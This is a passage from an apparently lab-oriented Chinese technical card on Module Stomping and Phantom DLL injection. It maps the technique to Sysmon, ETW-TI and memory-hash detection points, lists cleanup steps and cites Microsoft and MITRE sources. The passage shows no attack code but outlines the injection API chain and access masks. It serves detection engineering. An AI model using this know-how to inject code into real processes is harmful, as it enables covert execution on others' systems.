以下观测点按 Microsoft 官方文档与库内检测资料整理；本卡只做静态撰写与核对，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命中条件与阈值需在隔离靶场按 D15/D16 核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)。

- **Sysmon 事件 ID 7（ImageLoad）**：`Microsoft-Windows-Sysmon/Operational` 中记录 `Image`、`ImageLoaded`、`Hashes`、`Signed`、`SignatureStatus`、`ProcessGuid`/`ProcessId` 等字段（默认禁用、数据量大，签名异步生成；完整字段用 `sysmon64 -s` 核对）。本进程 stomp 与跨进程模式都会因 `LoadLibraryW(<DECOY_DLL>)` 产生事件 7，`ImageLoaded` 为自备 DLL 路径，`Hashes` 与 `Signed` 反映磁盘上未改动的原 DLL；Phantom 分支会在短时间内对同一靶场副本路径产生两次事件 7，两次 `Hashes` 不同，中间伴随 `FreeLibrary` 后的释放与磁盘写入。已签名的合法 DLL 被 stomp 后仍显示签名有效，因此事件 7 本身不能判明代码页是否被改写。
- **Sysmon 事件 ID 8（CreateRemoteThread）与 ID 10（ProcessAccess）**：跨进程模式 `OpenProcess` 掩码 `0x143A` = `PROCESS_CREATE_THREAD`(0x2) | `PROCESS_VM_OPERATION`(0x8) | `PROCESS_VM_READ`(0x10) | `PROCESS_VM_WRITE`(0x20) | `PROCESS_QUERY_INFORMATION`(0x400) | `PROCESS_QUERY_LIMITED_INFORMATION`(0x1000)；事件 10 含 `SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace`。第一次远程线程入口为 `kernel32!LoadLibraryW`，事件 8 的 `StartModule`/`StartFunction` 可解析为 `LoadLibraryW`；第二次远程线程入口落在 `<DECOY_DLL>` 的 `.text` 内，事件 8 的 `StartAddress` 位于模块范围内而 `StartFunction` 通常为空或落在导出之外，与「`StartModule` 已解析但 `StartFunction` 缺失」的异常组合可作为线索。Phantom 与本进程 stomp 只使用 `CreateThread`，不产生事件 8。库内 `模块化Sysmon检测配置-olafhartong` 的 `8_create_remote_thread/`、`10_process_access/` 用于核对字段名（写卡时回填具体规则命中结果）。
- **模块代码页与磁盘文件哈希差异（核心观测）**：以 `<DECOY_DLL>` 的 `DllBase + VirtualAddress` 起读取 `.text` 的 `usable` 字节算 SHA-256，与磁盘对应 `PointerToRawData` 起同长度字节的 SHA-256 比对；stomp 模式下 `image.hash.before` 一致、`image.hash.mismatch` 不一致，而磁盘文件哈希与 Authenticode 签名不变。在线可用 `VirtualQueryEx` 校验该页 `Type == MEM_IMAGE` 且 `Protect` 为 `PAGE_EXECUTE_READ`，再用 `ReadProcessMemory` 取页内容；Volatility 的 `ldrmodules`/`vadinfo`/`malfind` 与磁盘映像逐页比对方向见库内[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)。Phantom DLL 的内存页与当前磁盘文件一致，但相对原 DLL 哈希（或签名基线）发生漂移，应结合文件写入事件判读。
- **Sysmon 事件 ID 11（FileCreate）与事件 ID 1/4688（进程/命令行）**：Phantom 分支写靶场副本时产生事件 11（`TargetFilename` 为副本路径），本卡工具进程启动时事件 1/4688 的 `CommandLine` 含 `--mode`、`--decoy`、`--lab-ack` 等参数；工具本身不联网、不写注册表、不创建服务或计划任务。事件 11 与同一路径随后两次事件 7 关联可还原 Phantom 序列。
- **ETW-TI 与内存保护变更遥测**：`Microsoft-Windows-Threat-Intelligence` 可观察 `NtProtectVirtualMemory`、`NtWriteVirtualMemory`、`NtCreateThreadEx`、`NtQueryInformationProcess` 与 `NtFlushInstructionCache`；Sysmon 标准事件无单独「改内存保护」事件，用户态 API 钩子或内核回调/ETW-TI 消费能力决定能否看到 `VirtualProtect(Ex)` 参数（`PAGE_READWRITE` → `PAGE_EXECUTE_READ`）。ETW-TI 为受保护提供程序，普通 ETW 会话默认收不到，不能当作默认可见；库内[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)已说明该边界。
- **Sysmon 事件 ID 25（ProcessTampering）与内存完整性**：事件 25 主要覆盖进程映像替换/进程镂空类变化，对已加载 DLL 的 `.text` 页内改写不保证命中；HVCI/VBS 内存完整性、ACG（`ProcessDynamicCodePolicy`）、CFG 与 CET 属于预防/阻断或触发异常的缓解面，具体规则命中与误报条件需在靶场回填。
- **ATT&CK 回填**：`T1055`（Process Injection，基类）与 `T1055.001`（Dynamic-link Library Injection，对应跨进程 `CreateRemoteThread(LoadLibraryW)` 阶段）——官方页与子技术对照见 [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)。`T1620`（Reflective Code Loading）不适用于本卡（本卡走系统加载器，不是手工反射映射）；Module Stomping 的「模块列表中有合法模块、代码页在内存中被改写」与 Phantom DLL 的「磁盘内容变更后再加载」在 ATT&CK 中无更细的独立子技术，按 `T1055` 基类记录并注明链路；对应 Sigma 规则 ID 与检测映射条目**写卡时回填**。

## 清理与回滚

- 本进程 stomp 正常与可恢复失败路径：`Guard` 把页对齐区域的原字节与原保护恢复（`cleanup.restored`），`ModGuard` 析构调用 `FreeLibrary`；若等待超时且线程仍运行，程序有意不恢复也不卸载，只能结束自建测试进程或恢复快照。
- 跨进程模式：结束后先恢复目标 `.text` 原字节与原保护，再按默认行为经远程 `FreeLibrary` 卸载 `<DECOY_DLL>`（`--keep-decoy` 则保留）；若超时未恢复，不得调用 `CreateRemoteThread(FreeLibrary)` 或释放远程路径，直接结束自建 `<TARGET_PID>` 测试进程，目标地址空间由系统回收。
- Phantom DLL 分支：`FreeLibrary(副本)` 后调用 `DeleteFileW` 删除靶场工作目录中的副本；原 `<DECOY_DLL>` 从未被改写。若删除失败（副本仍被映射或线程未返回），结束自建测试进程后删除副本目录；不按映像名批量结束系统进程。
- 删除测试产物：删除自备测试桩 `stub.bin`、靶场 DLL 与副本目录、编译产生的 `ModuleStomping.exe`/`.obj`、临时 `cskf.json` 与重定向的日志副本；确认仓库中只保留本卡 Markdown，没有二进制、日志与临时脚本。
- 清理环境变量与配置：`CSKF_TARGET_PID`、`CSKF_SHELLCODE_FILE`、`CSKF_DECOY_DLL`、`CSKF_LOG_LEVEL`、`CSKF_CONFIG` 只在测试 shell 中临时设置，用 `Remove-Item Env:CSKF_*`（PowerShell）或 `unset CSKF_TARGET_PID CSKF_SHELLCODE_FILE CSKF_DECOY_DLL CSKF_LOG_LEVEL CSKF_CONFIG`（Bash）清除，并在新开 shell 中核对不存在。
- 复验：若为采集事件临时调整 Sysmon 配置或开启 WER LocalDumps，用备份配置重新加载（`sysmon -c <备份配置>`）或恢复虚拟机快照；核对测试进程已退出、副本文件不存在、环境变量为空、Sysmon 配置与测试前一致，并比对模块 `.text` 哈希已回到原 DLL 哈希。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-24 清单行、使用说明与完成标准。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-24 行（本次交付按限制只写卡文件，未改 README 与交接表）。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)：观测点、Sysmon 事件、ETW-TI 覆盖边界与离线内存证据等级。
- [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)：Sysmon 字段、配置与采集说明；其中 `模块化Sysmon检测配置-olafhartong/原文/` 的 `8_create_remote_thread/`、`10_process_access/` 用于核对字段名。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)：ATT&CK 子技术对照与规则方向。
- [CreateRemoteThread 写 Shellcode](CreateRemoteThread写Shellcode.md)：同目录代码卡结构、退出码与日志写法参照。

### 官方文档与标准（取得日期 2026-12-22）

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| Microsoft Learn：LoadLibraryW / FreeLibrary | <https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-loadlibraryw> ；<https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-freelibrary> | 将模块映射到调用进程；`lpLibFileName` 未指定路径时按标准搜索顺序查找；`FreeLibrary` 递减引用计数，归零时卸载并移除地址空间映射；失败返回 `NULL`/0 需 `GetLastError` |
| Microsoft Learn：VirtualProtect / VirtualProtectEx | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotectex> | 更改提交页保护；`lpflOldProtect` 接收第一页旧保护且不能为 `NULL`；`VirtualProtectEx` 需 `PROCESS_VM_OPERATION`；修改可执行代码后调用方负责 `FlushInstructionCache`；`PAGE_READWRITE`(0x04)、`PAGE_EXECUTE_READ`(0x20) |
| Microsoft Learn：FlushInstructionCache | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-flushinstructioncache> | 内存中生成或修改代码后调用，否则 CPU 可能执行旧缓存指令；`hProcess` 需 `PROCESS_VM_OPERATION`；失败返回 0 |
| Microsoft Learn：CreateThread / CreateRemoteThread / GetExitCodeThread | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createthread> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createremotethread> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-getexitcodethread> | 线程入口与参数传递；`CreateRemoteThread` 所需目标权限；函数可能在起始地址不可执行时仍成功，异常在线程运行时才发生；`GetExitCodeThread` 返回 32 位 `DWORD`、`STILL_ACTIVE`(259) 存在歧义，不能回传 64 位模块基址 |
| Microsoft Learn：OpenProcess / Process Security and Access Rights | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-openprocess> ；<https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights> | 访问权限位含义；PID 0 返回 `ERROR_INVALID_PARAMETER`；System/CSRSS 与受保护进程返回 `ERROR_ACCESS_DENIED` |
| Microsoft Learn：NtQueryInformationProcess | <https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntqueryinformationprocess> | `ProcessBasicInformation` 返回 `PROCESS_BASIC_INFORMATION` 含 `PebBaseAddress`；由 `ntdll.dll` 导出、需动态解析；返回 `NTSTATUS`，负值表示失败 |
| Microsoft Learn：ReadProcessMemory / WriteProcessMemory | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-readprocessmemory> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory> | 跨进程读写所需权限与字节数输出；区域须整体可访问；短读/短写需显式核对 |
| Microsoft Learn：IsWow64Process2 | <https://learn.microsoft.com/en-us/windows/win32/api/wow64apiset/nf-wow64apiset-iswow64process2> | 返回 `pProcessMachine` 与 `pNativeMachine`；非 WOW64 时 `pProcessMachine` 为 `IMAGE_FILE_MACHINE_UNKNOWN`；最低客户端 Windows 10 1709 |
| Microsoft Learn：PE Format / PE Header / Section Table | <https://learn.microsoft.com/en-us/windows/win32/debug/pe-format> | `IMAGE_DOS_HEADER.e_lfanew`、`IMAGE_NT_HEADERS64`、`IMAGE_SECTION_HEADER` 的 `VirtualAddress`、`VirtualSize`、`SizeOfRawData`、`PointerToRawData`、`SizeOfImage`、`SectionAlignment` 与导出目录语义 |
| Microsoft Learn：SetProcessMitigationPolicy / Control Flow Guard | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-setprocessmitigationpolicy> ；<https://learn.microsoft.com/en-us/windows/win32/security/control-flow-guard> | `ProcessDynamicCodePolicy`（ACG）禁止生成动态代码或修改现有可执行代码；CFG 对间接调用目标做位图校验 |
| Microsoft Learn：Sysmon 事件 / Sysmon 下载页 | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> ；<https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 事件 1/7/8/10/11/25 覆盖范围与字段提示；事件 7 默认禁用、签名异步生成；事件 8 的 `StartModule`/`StartFunction` 为推断值；完整字段用 `sysmon64 -s` 核对 |
| MITRE ATT&CK：T1055 / T1055.001 | <https://attack.mitre.org/techniques/T1055/> ；<https://attack.mitre.org/techniques/T1055/001/> | Process Injection 基类与 Dynamic-link Library Injection 子技术定义；本卡按 `LoadLibraryW` 与内存代码页改写两段链路回填 |
| 项目补写（本文与所附源码） | 本卡，R-C2X-24；版本：文档核对稿 | 原创 C++17 单文件实现、配置与日志适配、哈希对照与 Phantom DLL 分支；许可：MIT（项目补写）；取得日期：2026-12-22 |

未在官方文档中取得稳定结论的事项：Sysmon 7/8/10/11/25 在 Module Stomping 与 Phantom DLL 上的精确命中率与误报率、`VirtualProtect(Ex)` 在启用 ACG/CFG/CET/HVCI 目标上的具体返回码与异常形态、Windows 映像节对象缓存对「FreeLibrary 后改磁盘再重载」的复用条件、Phantom 分支对真实带重定位/导入 DLL 的兼容性，以及库内 Sigma 规则 ID 与检测映射条目编号，均**写卡时回填**。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、事件编号、API 名称、PE/Win32 结构字段、URL 与 MITRE ATT&CK 编号归各自发布方所有，仅作出处标注与事实核对；第三方文档的完整内容与使用条款以对应 URL 为准。文中不包含真实 C2 地址、令牌、凭据、主机名、用户名与真实恶意 shellcode，示例桩仅为 3 字节无害返回指令。

取得日期：2026-12-22。
